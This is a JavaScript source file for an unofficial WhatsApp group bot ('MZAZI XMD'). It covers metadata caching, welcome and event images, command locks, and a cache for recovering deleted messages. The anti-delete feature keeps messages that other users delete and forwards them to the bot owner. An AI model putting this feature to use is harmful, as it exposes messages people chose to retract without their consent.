const fs = require("fs");
const path = require("path");
const axios = require("axios");
const yts = require("yt-search");
const version = "3.0.0";
const chalk = require("chalk");
const crypto = require("crypto");
const randomUUID = () => crypto.randomUUID();
const ffmpeg = require("fluent-ffmpeg");
const { PassThrough } = require("stream");
const baileys = require("mzazibaileys");
const { sendButtons, sendInteractiveMessage } = require("./lib/interactive");
const { exec } = require("child_process");
const fetch = global.fetch || require("node-fetch");
const profiles = require("./lib/profiles");
const { loadJSON, saveJSON, runtime, formatBytes } = require("./helper/function.js");
const config = require("./settings.js");
const { requestPairingCode } = require("./whatsapp.js");
const { validatePhoneNumber } = require("./helper/generate.js");
const logger = require("./helper/logger.js");
const { logSystem } = require('./helper/logger.js'); // Adjust path as needed
const { logIncomingMessage, logGroupCommand, logContentEnabled } = require("./lib/chatLogger");
const { pingText, uptimeLabel } = require("./lib/pingText");
const classicReply = require("./lib/classicReply");
const catalogReply = require("./lib/catalogReply");
const eventInvite = require("./lib/eventInvite");

// Every reply is a classic text message. The phone-screen cards (lib/mzaziPhoneMenu)
// are a rich-response payload: phones draw them as a card that has to be opened,
// and some clients show the media bubble "can't verify the security of this media"
// instead. The classic text menus below cover the same ground in characters.
// Set CLASSIC_REPLIES_ONLY=0 to bring the card attempts back.
const CLASSIC_REPLIES_ONLY = process.env.CLASSIC_REPLIES_ONLY !== "0";
const { fancyName } = require("./lib/fancyName");

// ── GROUP METADATA CACHE ────────────────────────────────────────────────────
// Baileys reads group metadata over the wire. Every group message used to cause
// two of those fetches — one for the (now silent) logger, one for the admin and
// LID checks — which is where the lag on commands came from. One fetch is now
// shared by every caller for a minute, and concurrent callers wait on the same
// promise instead of racing.
// ── COMMANDS THAT MUST BE TYPED WITH A PREFIX ───────────────────────────────
// A session can run in "no prefix" mode, where every message is treated as a
// command. That is fine for `menu` or `ping`; it is not fine for the commands that
// mention the entire group, because a line of ordinary conversation containing one
// of these words pinged two hundred people. These names always need the prefix,
// whatever the session is set to.
//
// Override with PREFIX_ONLY_COMMANDS="tagall,mention,…" (comma separated).
const PREFIX_ONLY_COMMANDS = new Set(
  String(process.env.PREFIX_ONLY_COMMANDS
    || "tagall,tagall2,hidetagall,mention,callall,tagnotadmin")
    .split(",")
    .map((name) => name.trim().toLowerCase())
    .filter(Boolean),
);

const GROUP_META_TTL = 60_000;

// Never throws: a group lookup that fails should cost a group name, not the
// customer's command. Callers get an empty shell they can read participants
// from without a null check.
async function safeGroupMeta(conn, jid) {
  try {
    return await groupMetaOf(conn, jid);
  } catch {
    return { participants: [] };
  }
}

function groupMetaOf(conn, jid) {
  const store = conn.__groupMeta || (conn.__groupMeta = new Map());
  const key = String(jid);
  const hit = store.get(key);
  if (hit) {
    if (hit.pending) return hit.pending;
    if (Date.now() - hit.at < GROUP_META_TTL) return Promise.resolve(hit.value);
  }
  const entry = { at: Date.now(), value: null, pending: null };
  const t0 = Date.now();
  entry.pending = Promise.resolve(conn.groupMetadata(key))
    .then((v) => {
      entry.value = v; entry.at = Date.now(); entry.pending = null;
      if (process.env.PERF_LOG === "1") console.log(`[perf] groupMetadata ${key.split("@")[0]} ${Date.now() - t0}ms`);
      return v;
    })
    .catch((e) => { store.delete(key); throw e; });
  store.set(key, entry);
  return entry.pending;
}

const waPanel = require("./lib/waPanel.js"); // WhatsApp panel reseller flow (.panel/.unlimited)
const { syncRemoteCommands, getRemoteCommand, listRemoteCommands, runRemoteCommand, getRemoteStatus } = require("./lib/remoteCommands.js");
// Commands the engine handles itself, so they never appear in the imported registry
// and getRemoteCommand() would not recognise them.
const ENGINE_COMMANDS = ["synccmd", "sync", "remote", "autoviewstatus", "autolikestatus", "setautolikeemoji", "autoread", "autotyping", "autorecording", "autoreact", "autostatus", "autolike", "antiviewoncegc", "antidelete", "update", "updates", "changelog", "commands", "cmds", "allcommands", "catalog", "alltest"];

// ── Messages THIS bot sent ───────────────────────────────────────────────────
// Recorded so the bot never reads its own reply back as input. In a self-chat every
// message is `fromMe`, so `fromMe` cannot separate the owner's from ours. Recording
// the message ID alone was NOT enough — the echo did not always carry the id
// sendMessage returned, and the spam carried on — so the TEXT is recorded too. See
// lib/ownMessages.js.
const ownMessages = require("./lib/ownMessages");
const { handleGroupLockEvent } = require("./lib/groupLock.js");
// The one-emoji rule for status reactions — see lib/statusEmoji.js.
const { isSingleEmoji, DEFAULT_EMOJI, DEFAULT_EMOJI_SET, parseEmojiList, resolveEmojiList } = require("./lib/statusEmoji");
const { getMzaziApiKey, getSetting } = require("./lib/settings");
// This bot's visual identity — accent, badge, banner ornaments, card palette.
// Values come from settings.js `theme`; see lib/theme.js.
const theme = require("./lib/theme.js");
// MZAZI XMD's own menus — see lib/menus.js for why they are rendered rather than
// read from the stored command rows.
const menus = require("./lib/menus.js");
const { db, saveDB } = require("./lib/database");
const {
  PAIRING_COMMAND,
  getWhatsappUserId,
  resolveWhatsappAccountId,
  getPlanSummary,
  getWhatsappSubscription,
  createWhatsappPayment,
  verifyWhatsappPayment,
  canAddDevice,
  syncSessionToDb,
  PLANS,
} = require("./lib/whatsappBilling");
const os = require("os");
const { downloadMediaMessage, generateWAMessageFromContent, proto, prepareWAMessageMedia } = require("mzazibaileys");

const pino = require("pino");
const { sendButtonMessage } = require("./lib/buttons");
// Menus index their rows when they are sent, so a tap that comes back without its
// id — which is what happens in a group — can still be traced to a command.
const interactiveRows = require("./lib/interactiveRows");

// ═══════════════════════════════════════════════════════════════════════════
// CANVAS — GROUP EVENT IMAGE GENERATOR
// Generates cute professional images for welcome, goodbye, and group events.
// Falls back to text if the 'canvas' package is not installed.
// ═══════════════════════════════════════════════════════════════════════════

// ═══════════════════════════════════════════════════════════════════════════
// CANVAS — GROUP EVENT IMAGE GENERATOR
// Generates cute professional images for welcome, goodbye, and group events.
// Falls back to text if the 'canvas' package is not installed.
// ═══════════════════════════════════════════════════════════════════════════
let _createCanvas = null;
let _loadImage = null;
try {
  const _canvasMod = require("canvas");
  _createCanvas = _canvasMod.createCanvas;
  _loadImage = _canvasMod.loadImage;
} catch {}

function _roundedRect(ctx, x, y, w, h, r) {
  ctx.beginPath();
  ctx.moveTo(x + r, y); ctx.lineTo(x + w - r, y);
  ctx.quadraticCurveTo(x + w, y, x + w, y + r);
  ctx.lineTo(x + w, y + h - r);
  ctx.quadraticCurveTo(x + w, y + h, x + w - r, y + h);
  ctx.lineTo(x + r, y + h);
  ctx.quadraticCurveTo(x, y + h, x, y + h - r);
  ctx.lineTo(x, y + r);
  ctx.quadraticCurveTo(x, y, x + r, y);
  ctx.closePath();
}

function _truncate(str, max) {
  return str && str.length > max ? str.slice(0, max) + "…" : str || "";
}

function _drawAvatarFallback(ctx, cx, cy, radius, accent) {
  const grad = ctx.createRadialGradient(cx, cy - radius * 0.15, radius * 0.1, cx, cy, radius);
  // Brand-tinted: a MZAZI XMD fallback avatar is blue-dark, a QUARTZ XD one green-dark.
  grad.addColorStop(0, theme.background[1]); grad.addColorStop(1, theme.background[0]);
  ctx.fillStyle = grad; ctx.fill();
  ctx.globalAlpha = 0.65; ctx.fillStyle = accent;
  ctx.beginPath(); ctx.arc(cx, cy - radius * 0.18, radius * 0.36, 0, Math.PI * 2); ctx.fill();
  ctx.beginPath(); ctx.ellipse(cx, cy + radius * 0.52, radius * 0.52, radius * 0.38, 0, Math.PI, 0); ctx.fill();
  ctx.globalAlpha = 1;
}



async function _drawAvatar(ctx, cx, cy, radius, profilePicUrl, accent) {
  ctx.save();
  ctx.shadowColor = accent;
  ctx.shadowBlur = 28;
  ctx.beginPath(); ctx.arc(cx, cy, radius + 6, 0, Math.PI * 2);
  ctx.strokeStyle = accent; ctx.lineWidth = 3.5; ctx.stroke();
  ctx.shadowBlur = 0;
  ctx.beginPath(); ctx.arc(cx, cy, radius, 0, Math.PI * 2); ctx.closePath(); ctx.clip();
  if (profilePicUrl && _loadImage) {
    try {
      const img = await _loadImage(profilePicUrl);
      ctx.drawImage(img, cx - radius, cy - radius, radius * 2, radius * 2);
    } catch { _drawAvatarFallback(ctx, cx, cy, radius, accent); }
  } else {
    _drawAvatarFallback(ctx, cx, cy, radius, accent);
  }
  ctx.restore();
}

// The divider takes this bot's brand accent — the `accent` argument was accepted
// here and then never used — and the badge is this bot's emoji signature. So a
// card is identifiable as its own bot's even when the event palette is semantic
// (gold for a promotion, red for a removal) instead of brand-coloured.
function _drawBrandFooter(ctx, W, y, botName, accent) {
  ctx.globalAlpha = 0.22; ctx.strokeStyle = accent || "#ffffff"; ctx.lineWidth = 1;
  ctx.beginPath(); ctx.moveTo(120, y - 14); ctx.lineTo(W - 120, y - 14); ctx.stroke();
  ctx.globalAlpha = 1;
  ctx.font = "italic 13px Arial"; ctx.fillStyle = "rgba(255,255,255,0.4)"; ctx.textAlign = "center";
  ctx.fillText(`🤖 ${botName} ${theme.badge}  •  Mzazi Tech Inc`, W / 2, y);
}

async function generateWelcomeImage({ memberNumber, groupName, memberCount, profilePicUrl }) {
  if (!_createCanvas) return null;
  const W = 800, H = 570;
  const canvas = _createCanvas(W, H);
  const ctx = canvas.getContext("2d");
  const A = theme.accent, A2 = theme.accent2;
  const botName = config.botName || "MZAZI XMD";

  const bg = ctx.createLinearGradient(0, 0, W, H);
  bg.addColorStop(0, theme.background[0]); bg.addColorStop(0.5, theme.background[1]); bg.addColorStop(1, theme.background[2]);
  ctx.fillStyle = bg; ctx.fillRect(0, 0, W, H);

  ctx.globalAlpha = 0.055; ctx.fillStyle = A;
  ctx.beginPath(); ctx.arc(720, 80, 160, 0, Math.PI * 2); ctx.fill();
  ctx.beginPath(); ctx.arc(70, 490, 120, 0, Math.PI * 2); ctx.fill();
  ctx.globalAlpha = 0.09; ctx.fillStyle = "#ffffff";
  [[55,55,2.5],[195,28,1.5],[620,28,2],[752,62,1.5],[38,200,1],[782,195,1.5],
   [88,400,2],[712,430,1.5],[400,18,2],[350,555,1.5],[650,510,1],[130,530,1.2]]
    .forEach(([dx,dy,dr]) => { ctx.beginPath(); ctx.arc(dx,dy,dr,0,Math.PI*2); ctx.fill(); });
  ctx.globalAlpha = 1;

  const bar = ctx.createLinearGradient(0, 0, W, 0);
  bar.addColorStop(0, A); bar.addColorStop(0.5, A2); bar.addColorStop(1, A);
  ctx.fillStyle = bar; ctx.fillRect(0, 0, W, 8);
  ctx.fillStyle = bar; ctx.fillRect(0, H - 8, W, 8);

  ctx.globalAlpha = 0.09; _roundedRect(ctx, 38, 22, W - 76, H - 44, 32);
  ctx.fillStyle = "#ffffff"; ctx.fill();
  ctx.globalAlpha = 0.16; ctx.strokeStyle = A; ctx.lineWidth = 1.5;
  _roundedRect(ctx, 38, 22, W - 76, H - 44, 32); ctx.stroke();
  ctx.globalAlpha = 1;

  await _drawAvatar(ctx, W / 2, 148, 82, profilePicUrl, A);

  const tg = ctx.createLinearGradient(180, 0, 620, 0);
  tg.addColorStop(0, A); tg.addColorStop(0.5, A2); tg.addColorStop(1, A);
  ctx.font = "bold 58px Arial"; ctx.fillStyle = tg; ctx.textAlign = "center";
  ctx.shadowColor = theme.glow; ctx.shadowBlur = 20;
  ctx.fillText("🎉  WELCOME!", W / 2, 295); ctx.shadowBlur = 0;

  ctx.font = "bold 27px Arial"; ctx.fillStyle = "#ffffff";
  ctx.fillText(`+${memberNumber}`, W / 2, 335);

  const bW = 290, bH = 36, bX = (W - bW) / 2, bY = 352;
  ctx.globalAlpha = 0.22; _roundedRect(ctx, bX, bY, bW, bH, 18);
  ctx.fillStyle = A; ctx.fill();
  ctx.globalAlpha = 0.45; ctx.strokeStyle = A2; ctx.lineWidth = 1;
  _roundedRect(ctx, bX, bY, bW, bH, 18); ctx.stroke(); ctx.globalAlpha = 1;
  ctx.font = "bold 15px Arial"; ctx.fillStyle = A2;
  ctx.fillText("✅   JOINED THE GROUP", W / 2, bY + 24);

  ctx.globalAlpha = 0.18; ctx.strokeStyle = A; ctx.lineWidth = 1;
  ctx.beginPath(); ctx.moveTo(160, 406); ctx.lineTo(W - 160, 406); ctx.stroke(); ctx.globalAlpha = 1;

  ctx.font = "21px Arial"; ctx.fillStyle = "rgba(255,255,255,0.85)";
  ctx.fillText(`📌  ${_truncate(groupName, 36)}`, W / 2, 440);

  ctx.font = "bold 16px Arial"; ctx.fillStyle = A;
  ctx.fillText(`👥  Member #${memberCount}`, W / 2, 474);

  ctx.font = "14px Arial"; ctx.fillStyle = "rgba(255,255,255,0.32)";
  ctx.fillText("We are so glad to have you here ✨", W / 2, 502);

  _drawBrandFooter(ctx, W, 534, botName, A);

  return canvas.toBuffer("image/png");
}

async function generateGoodbyeImage({ memberNumber, groupName, profilePicUrl }) {
  if (!_createCanvas) return null;
  const W = 800, H = 540;
  const canvas = _createCanvas(W, H);
  const ctx = canvas.getContext("2d");
  const A = "#e94560", A2 = "#ff6b8a";
  const botName = config.botName || "MZAZI XMD";

  const bg = ctx.createLinearGradient(0, 0, W, H);
  bg.addColorStop(0, "#0e0c1e"); bg.addColorStop(0.5, "#1a1438"); bg.addColorStop(1, "#0e0c1e");
  ctx.fillStyle = bg; ctx.fillRect(0, 0, W, H);

  ctx.globalAlpha = 0.055; ctx.fillStyle = A;
  ctx.beginPath(); ctx.arc(700, 80, 150, 0, Math.PI * 2); ctx.fill();
  ctx.beginPath(); ctx.arc(80, 470, 110, 0, Math.PI * 2); ctx.fill();
  ctx.globalAlpha = 0.12; ctx.fillStyle = "#ffffff";
  [[78,48,2.5],[198,76,1.5],[352,36,2],[502,68,1.5],[658,36,2.5],[742,88,1.5],
   [142,400,1.5],[302,418,2],[482,440,1.5],[618,408,2],[718,388,1.5],[58,235,1],[775,225,1.5]]
    .forEach(([sx,sy,sr]) => { ctx.beginPath(); ctx.arc(sx,sy,sr,0,Math.PI*2); ctx.fill(); });
  ctx.globalAlpha = 1;

  const bar = ctx.createLinearGradient(0, 0, W, 0);
  bar.addColorStop(0, A); bar.addColorStop(0.5, A2); bar.addColorStop(1, A);
  ctx.fillStyle = bar; ctx.fillRect(0, 0, W, 8);
  ctx.fillStyle = bar; ctx.fillRect(0, H - 8, W, 8);

  ctx.globalAlpha = 0.09; _roundedRect(ctx, 38, 22, W - 76, H - 44, 32);
  ctx.fillStyle = "#ffffff"; ctx.fill();
  ctx.globalAlpha = 0.16; ctx.strokeStyle = A; ctx.lineWidth = 1.5;
  _roundedRect(ctx, 38, 22, W - 76, H - 44, 32); ctx.stroke(); ctx.globalAlpha = 1;

  await _drawAvatar(ctx, W / 2, 140, 78, profilePicUrl, A);

  const tg = ctx.createLinearGradient(180, 0, 620, 0);
  tg.addColorStop(0, A); tg.addColorStop(0.5, A2); tg.addColorStop(1, A);
  ctx.font = "bold 56px Arial"; ctx.fillStyle = tg; ctx.textAlign = "center";
  ctx.shadowColor = "rgba(233,69,96,0.5)"; ctx.shadowBlur = 20;
  ctx.fillText("🌙  GOODBYE...", W / 2, 278); ctx.shadowBlur = 0;

  ctx.font = "bold 27px Arial"; ctx.fillStyle = "#ffffff";
  ctx.fillText(`+${memberNumber}`, W / 2, 316);

  const bW = 280, bH = 36, bX = (W - bW) / 2, bY = 333;
  ctx.globalAlpha = 0.2; _roundedRect(ctx, bX, bY, bW, bH, 18);
  ctx.fillStyle = A; ctx.fill();
  ctx.globalAlpha = 0.4; ctx.strokeStyle = A2; ctx.lineWidth = 1;
  _roundedRect(ctx, bX, bY, bW, bH, 18); ctx.stroke(); ctx.globalAlpha = 1;
  ctx.font = "bold 15px Arial"; ctx.fillStyle = A2;
  ctx.fillText("👋   LEFT THE GROUP", W / 2, bY + 24);

  ctx.globalAlpha = 0.18; ctx.strokeStyle = A; ctx.lineWidth = 1;
  ctx.beginPath(); ctx.moveTo(160, 385); ctx.lineTo(W - 160, 385); ctx.stroke(); ctx.globalAlpha = 1;

  ctx.font = "21px Arial"; ctx.fillStyle = "rgba(255,255,255,0.82)";
  ctx.fillText(`📌  ${_truncate(groupName, 36)}`, W / 2, 418);

  ctx.font = "italic 14px Arial"; ctx.fillStyle = "rgba(255,255,255,0.34)";
  ctx.fillText("Thank you for being part of our family 💙", W / 2, 452);
  ctx.fillText("Until we meet again... 🌠", W / 2, 474);

  _drawBrandFooter(ctx, W, 506, botName, A);

  return canvas.toBuffer("image/png");
}

async function generateEventImage({ memberNumber, eventType, groupName, details = "", profilePicUrl }) {
  if (!_createCanvas) return null;
  const W = 800, H = 540;
  const canvas = _createCanvas(W, H);
  const ctx = canvas.getContext("2d");
  const botName = config.botName || "MZAZI XMD";

  const THEMES = {
    promote:     { bg:["#120a28","#261650","#120a28"], A:"#f0c040", A2:"#ffd700", badge:"👑   PROMOTED TO ADMIN",    title:"PROMOTED!" },
    demote:      { bg:["#200e00","#3e1c00","#200e00"], A:"#ff8c42", A2:"#ffa760", badge:"📉   ADMIN RIGHTS REMOVED",  title:"DEMOTED"   },
    remove:      { bg:["#180000","#300000","#180000"], A:"#e94560", A2:"#ff6b8a", badge:"🚪   REMOVED FROM GROUP",    title:"REMOVED"   },
    // "Joined" is the one event whose colour IS the brand colour rather than a
    // semantic one (gold = promoted, red = removed), so it follows this bot's
    // accent instead of QUARTZ XD's green.
    add:         { bg:[theme.background[0],theme.background[1],theme.background[2]], A:theme.accent, A2:theme.accent2, badge:"✅   JOINED THE GROUP",      title:"JOINED!"   },
    description: { bg:["#090f28","#10204a","#090f28"], A:"#5b9fff", A2:"#7eb8ff", badge:"📝   DESCRIPTION UPDATED",  title:"INFO UPDATE"},
    subject:     { bg:["#180e00","#2e1c00","#180e00"], A:"#ffcc44", A2:"#ffe066", badge:"✏️   GROUP RENAMED",         title:"RENAMED"   },
    default:     { bg:["#090f28","#101e3c","#090f28"], A:"#4a9fff", A2:"#73b4ff", badge:"📢   GROUP EVENT",           title:"UPDATE"    },
  };
  const t = THEMES[eventType] || THEMES.default;

  const bg = ctx.createLinearGradient(0, 0, W, H);
  bg.addColorStop(0, t.bg[0]); bg.addColorStop(0.5, t.bg[1]); bg.addColorStop(1, t.bg[2]);
  ctx.fillStyle = bg; ctx.fillRect(0, 0, W, H);

  ctx.globalAlpha = 0.055; ctx.fillStyle = t.A;
  ctx.beginPath(); ctx.arc(700, 80, 150, 0, Math.PI * 2); ctx.fill();
  ctx.beginPath(); ctx.arc(80, 470, 110, 0, Math.PI * 2); ctx.fill();
  ctx.globalAlpha = 0.1; ctx.fillStyle = "#ffffff";
  [[50,48,2.5],[190,26,1.5],[630,24,2],[752,58,1.5],[38,208,1],[782,198,1.5],[78,408,2],[718,418,1.5]]
    .forEach(([px,py,pr]) => { ctx.beginPath(); ctx.arc(px,py,pr,0,Math.PI*2); ctx.fill(); });
  ctx.globalAlpha = 1;

  const bar = ctx.createLinearGradient(0, 0, W, 0);
  bar.addColorStop(0, t.A); bar.addColorStop(0.5, t.A2); bar.addColorStop(1, t.A);
  ctx.fillStyle = bar; ctx.fillRect(0, 0, W, 8);
  ctx.fillStyle = bar; ctx.fillRect(0, H - 8, W, 8);

  ctx.globalAlpha = 0.09; _roundedRect(ctx, 38, 22, W - 76, H - 44, 32);
  ctx.fillStyle = "#ffffff"; ctx.fill();
  ctx.globalAlpha = 0.16; ctx.strokeStyle = t.A; ctx.lineWidth = 1.5;
  _roundedRect(ctx, 38, 22, W - 76, H - 44, 32); ctx.stroke(); ctx.globalAlpha = 1;

  await _drawAvatar(ctx, W / 2, 140, 76, profilePicUrl, t.A);

  const tg = ctx.createLinearGradient(180, 0, 620, 0);
  tg.addColorStop(0, t.A); tg.addColorStop(0.5, t.A2); tg.addColorStop(1, t.A);
  ctx.font = "bold 54px Arial"; ctx.fillStyle = tg; ctx.textAlign = "center";
  ctx.shadowColor = t.A + "88"; ctx.shadowBlur = 20;
  ctx.fillText(t.title, W / 2, 278); ctx.shadowBlur = 0;

  if (memberNumber) {
    ctx.font = "bold 26px Arial"; ctx.fillStyle = "#ffffff";
    ctx.fillText(`+${memberNumber}`, W / 2, 316);
  }

  const bW = 320, bH = 36, bX = (W - bW) / 2, bY = memberNumber ? 333 : 316;
  ctx.globalAlpha = 0.2; _roundedRect(ctx, bX, bY, bW, bH, 18);
  ctx.fillStyle = t.A; ctx.fill();
  ctx.globalAlpha = 0.4; ctx.strokeStyle = t.A2; ctx.lineWidth = 1;
  _roundedRect(ctx, bX, bY, bW, bH, 18); ctx.stroke(); ctx.globalAlpha = 1;
  ctx.font = "bold 14px Arial"; ctx.fillStyle = t.A2;
  ctx.fillText(t.badge, W / 2, bY + 24);

  ctx.globalAlpha = 0.18; ctx.strokeStyle = t.A; ctx.lineWidth = 1;
  ctx.beginPath(); ctx.moveTo(160, 390); ctx.lineTo(W - 160, 390); ctx.stroke(); ctx.globalAlpha = 1;

  ctx.font = "21px Arial"; ctx.fillStyle = "rgba(255,255,255,0.82)";
  ctx.fillText(`📌  ${_truncate(groupName, 36)}`, W / 2, 424);

  if (details && details !== t.badge) {
    ctx.font = "italic 14px Arial"; ctx.fillStyle = "rgba(255,255,255,0.38)";
    ctx.fillText(_truncate(details, 60), W / 2, 456);
  }

  ctx.font = "13px Arial"; ctx.fillStyle = "rgba(255,255,255,0.25)";
  ctx.fillText(new Date().toLocaleString(), W / 2, 476);

  _drawBrandFooter(ctx, W, 506, botName, t.A);

  return canvas.toBuffer("image/png");
}

// ── Group participant event handler (register in whatsapp.js) ────────────────
// mzazi.ev.on("group-participants.update", (u) => handleGroupParticipantsUpdate(mzazi, u));
// mzazi.ev.on("groups.update", (u) => handleGroupsUpdateEvent(mzazi, u));

async function handleGroupParticipantsUpdate(mzazi, update) {
  try {
    const { id: groupJid, participants, action } = update;
    if (!groupJid || !participants?.length) return;
    const botPhoneNum = mzazi.user?.id?.split("@")[0]?.split(":")[0] ?? "";
    const sessFile = (name) => `./database/sessions/${botPhoneNum}/${name}`;
    const _loadJ = (p, d) => { try { return JSON.parse(fs.readFileSync(p, "utf8")); } catch { return d; } };
    const gs = (_loadJ(sessFile("groups.json"), {}))[groupJid] || {};

    let groupName = groupJid, memberCount = 0;
    try { const meta = await mzazi.groupMetadata(groupJid); groupName = meta.subject || groupJid; memberCount = meta.participants?.length || 0; } catch {}

    for (const participantJid of participants) {
      const memberNumber = participantJid.split("@")[0].split(":")[0].replace(/\D/g, "");

      // Fetch profile picture — silently fall back to null if unavailable
      let profilePicUrl = null;
      try { profilePicUrl = await mzazi.profilePictureUrl(participantJid, "image"); } catch {}

      if (action === "add" && gs.welcome) {
        const caption = theme.restyle(
          `╔════════════════════╗\n║   🎉 *WELCOME* 🎉   ║\n╚════════════════════╝\n\n` +
          `✨ @${memberNumber} just joined!\n\n📌 *Group:* ${groupName}\n👥 *Total Members:* ${memberCount}\n\n_We are so glad to have you here!_ 🌟`);
        try {
          const img = await generateWelcomeImage({ memberNumber, groupName, memberCount, profilePicUrl });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption, mentions: [participantJid] });
          else await mzazi.sendMessage(groupJid, { text: caption, mentions: [participantJid] });
        } catch { await mzazi.sendMessage(groupJid, { text: `👋 Welcome @${memberNumber}! 🎉`, mentions: [participantJid] }).catch(() => {}); }
      }

      else if (action === "remove" && gs.goodbye) {
        const caption = theme.restyle(
          `╔════════════════════╗\n║   🌙 *GOODBYE* 🌙   ║\n╚════════════════════╝\n\n` +
          `💔 @${memberNumber} has left.\n\n📌 *Group:* ${groupName}\n\n_Thank you for being with us. Until we meet again..._ 🌠`);
        try {
          const img = await generateGoodbyeImage({ memberNumber, groupName, profilePicUrl });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption, mentions: [participantJid] });
          else await mzazi.sendMessage(groupJid, { text: caption, mentions: [participantJid] });
        } catch { await mzazi.sendMessage(groupJid, { text: `👋 Goodbye @${memberNumber}! 💙`, mentions: [participantJid] }).catch(() => {}); }
      }

      else if (action === "promote" && gs.events) {
        const caption = theme.restyle(
          `╔════════════════════╗\n║  👑 *PROMOTED!* 👑  ║\n╚════════════════════╝\n\n` +
          `⭐ @${memberNumber} has been promoted!\n🎖️ *New Role:* Admin\n\n📌 *Group:* ${groupName}\n\n_Congratulations! 🎉_`);
        try {
          const img = await generateEventImage({ memberNumber, eventType: "promote", groupName, profilePicUrl });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption, mentions: [participantJid] });
          else await mzazi.sendMessage(groupJid, { text: caption, mentions: [participantJid] });
        } catch { await mzazi.sendMessage(groupJid, { text: `👑 @${memberNumber} promoted to Admin! 🎉`, mentions: [participantJid] }).catch(() => {}); }
      }

      else if (action === "demote" && gs.events) {
        const caption = theme.restyle(
          `╔════════════════════╗\n║  📉 *DEMOTED* 📉   ║\n╚════════════════════╝\n\n` +
          `@${memberNumber} has been demoted.\n🔻 *Admin rights removed*\n\n📌 *Group:* ${groupName}`);
        try {
          const img = await generateEventImage({ memberNumber, eventType: "demote", groupName, profilePicUrl });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption, mentions: [participantJid] });
          else await mzazi.sendMessage(groupJid, { text: caption, mentions: [participantJid] });
        } catch { await mzazi.sendMessage(groupJid, { text: `📉 @${memberNumber} demoted from Admin.`, mentions: [participantJid] }).catch(() => {}); }
      }
    }
  } catch (e) { logger.error("[GroupEvents] handleGroupParticipantsUpdate error:", e?.message); }
}

async function handleGroupsUpdateEvent(mzazi, updates) {
  const botPhoneNum = mzazi.user?.id?.split("@")[0]?.split(":")[0] ?? "";
  const _loadJ = (p, d) => { try { return JSON.parse(fs.readFileSync(p, "utf8")); } catch { return d; } };
  for (const update of updates) {
    try {
      const groupJid = update.id;
      if (!groupJid) continue;
      const gs = (_loadJ(`./database/sessions/${botPhoneNum}/groups.json`, {}))[groupJid] || {};
      if (!gs.events) continue;
      let groupName = groupJid;
      try { const meta = await mzazi.groupMetadata(groupJid); groupName = meta.subject || groupJid; } catch {}

      if (update.subject !== undefined) {
        const caption = theme.restyle(`╔════════════════════╗\n║  ✏️ *RENAMED* ✏️   ║\n╚════════════════════╝\n\n📌 Group name changed to:\n*${update.subject}*`);
        try {
          const img = await generateEventImage({ memberNumber: "", eventType: "subject", groupName: update.subject, details: `Was: ${groupName}` });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption });
          else await mzazi.sendMessage(groupJid, { text: caption });
        } catch { await mzazi.sendMessage(groupJid, { text: caption }).catch(() => {}); }
      }

      if (update.desc !== undefined) {
        const caption = theme.restyle(`╔════════════════════╗\n║  📝 *INFO UPDATE* 📝║\n╚════════════════════╝\n\n📌 *Group:* ${groupName}\n\nNew description:\n_${_truncate(update.desc, 200)}_`);
        try {
          const img = await generateEventImage({ memberNumber: "", eventType: "description", groupName, details: _truncate(update.desc, 60) });
          if (img) await mzazi.sendMessage(groupJid, { image: img, caption });
          else await mzazi.sendMessage(groupJid, { text: caption });
        } catch { await mzazi.sendMessage(groupJid, { text: caption }).catch(() => {}); }
      }
    } catch (e) { logger.error("[GroupEvents] handleGroupsUpdateEvent error:", e?.message); }
  }
}

// ========================== HELPERS =========================

// ─────────────────────────────────────────────────────────────────────────────
// STICKER COMMAND SYSTEM — STARTUP LOADER
// PLACEMENT: Near the very top of the file, before module.exports handler.
//
// Loads the sticker→command map from disk into memory so every incoming
// message can be matched instantly without a disk read per message.
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Strips domain, device suffix (:0, :2, etc.) and non-numeric chars.
 * "123456789:0@s.whatsapp.net" → "123456789"
 * "123456789@g.us"             → "123456789"
 * "123456789@s.whatsapp.net"   → "123456789"
 */
const normalizeJid = (jid = "") => {
  if (!jid || typeof jid !== "string") return "";
  return jid.split("@")[0].split(":")[0].replace(/[^0-9]/g, "");
};

const jidToNumber = (jid) => {
  if (!jid || typeof jid !== "string") return "";
  return jid.split("@")[0].split(":")[0];
};

// Commands blocked by the per-group lock (lockgc) for non-authorized senders:
// mass member removal + promote/demote (admin changes).
const GROUP_LOCK_CMDS = [
  "kickall", "fuckruto", "wantam", "fuckmzazi", "mzaziwipeall",
  "promote", "demote", "promotemember", "promoteuser", "promotenum",
  "demotemember", "demoteuser", "demotenum", "adminuser", "unadmin",
  "promotemyself", "promosi",
];

const ensureDir = (dir) => {
  if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
};

const URL_REGEX = /(https?:\/\/[^\s]+|wa\.me\/[^\s]+|chat\.whatsapp\.com\/[^\s]+|www\.[^\s]+)/i;

// ========================== DATABASE ==========================
// paidUsers is now per-session — loaded inside handler after botPhoneNum is known
// Legacy global kept as empty fallback so nothing breaks before botPhoneNum resolves
const paidUsers = [];
const savePaidData = () => {};

// ── ANTI-DELETE MESSAGE CACHE ──────────────────────────────────────────────
// Baileys revoke payloads refer to the original message key. Keep the chat,
// participant, and device in the cache key so identical IDs from different
// chats cannot restore the wrong message.
const messageCache = new Map();
// Largest deleted attachment this bot will pull down and re-upload to the
// owner. The media is decrypted into memory to be forwarded, and the process
// runs in a shared container — a large video is how the bot OOMs. Anything
// bigger still produces the text notice, with its type and size, and a warning
// in the log rather than a dead bot.
const ANTI_DELETE_MAX_FORWARD_BYTES = 64 * 1024 * 1024;
const antiDeleteCacheKey = (key = {}, fallbackChatId = "") => [
  key.remoteJid || fallbackChatId || "",
  key.participant || "",
  key.fromMe ? "1" : "0",
  key.id || "",
].join("|");

const findCachedAntiDeleteMessage = (revokedKey = {}) => {
  if (!revokedKey.id) return null;

  const exact = messageCache.get(antiDeleteCacheKey(revokedKey));
  if (exact) return exact;

  // Some Baileys versions omit remoteJid/participant from the revoke key.
  // Search by ID, preferring matching chat and participant when available.
  const matches = [...messageCache.values()].filter((item) => item.key?.id === revokedKey.id);
  if (!matches.length) return null;
  return matches.find((item) =>
    (!revokedKey.remoteJid || item.key.remoteJid === revokedKey.remoteJid) &&
    (!revokedKey.participant || item.key.participant === revokedKey.participant)
  ) || matches[0];
};

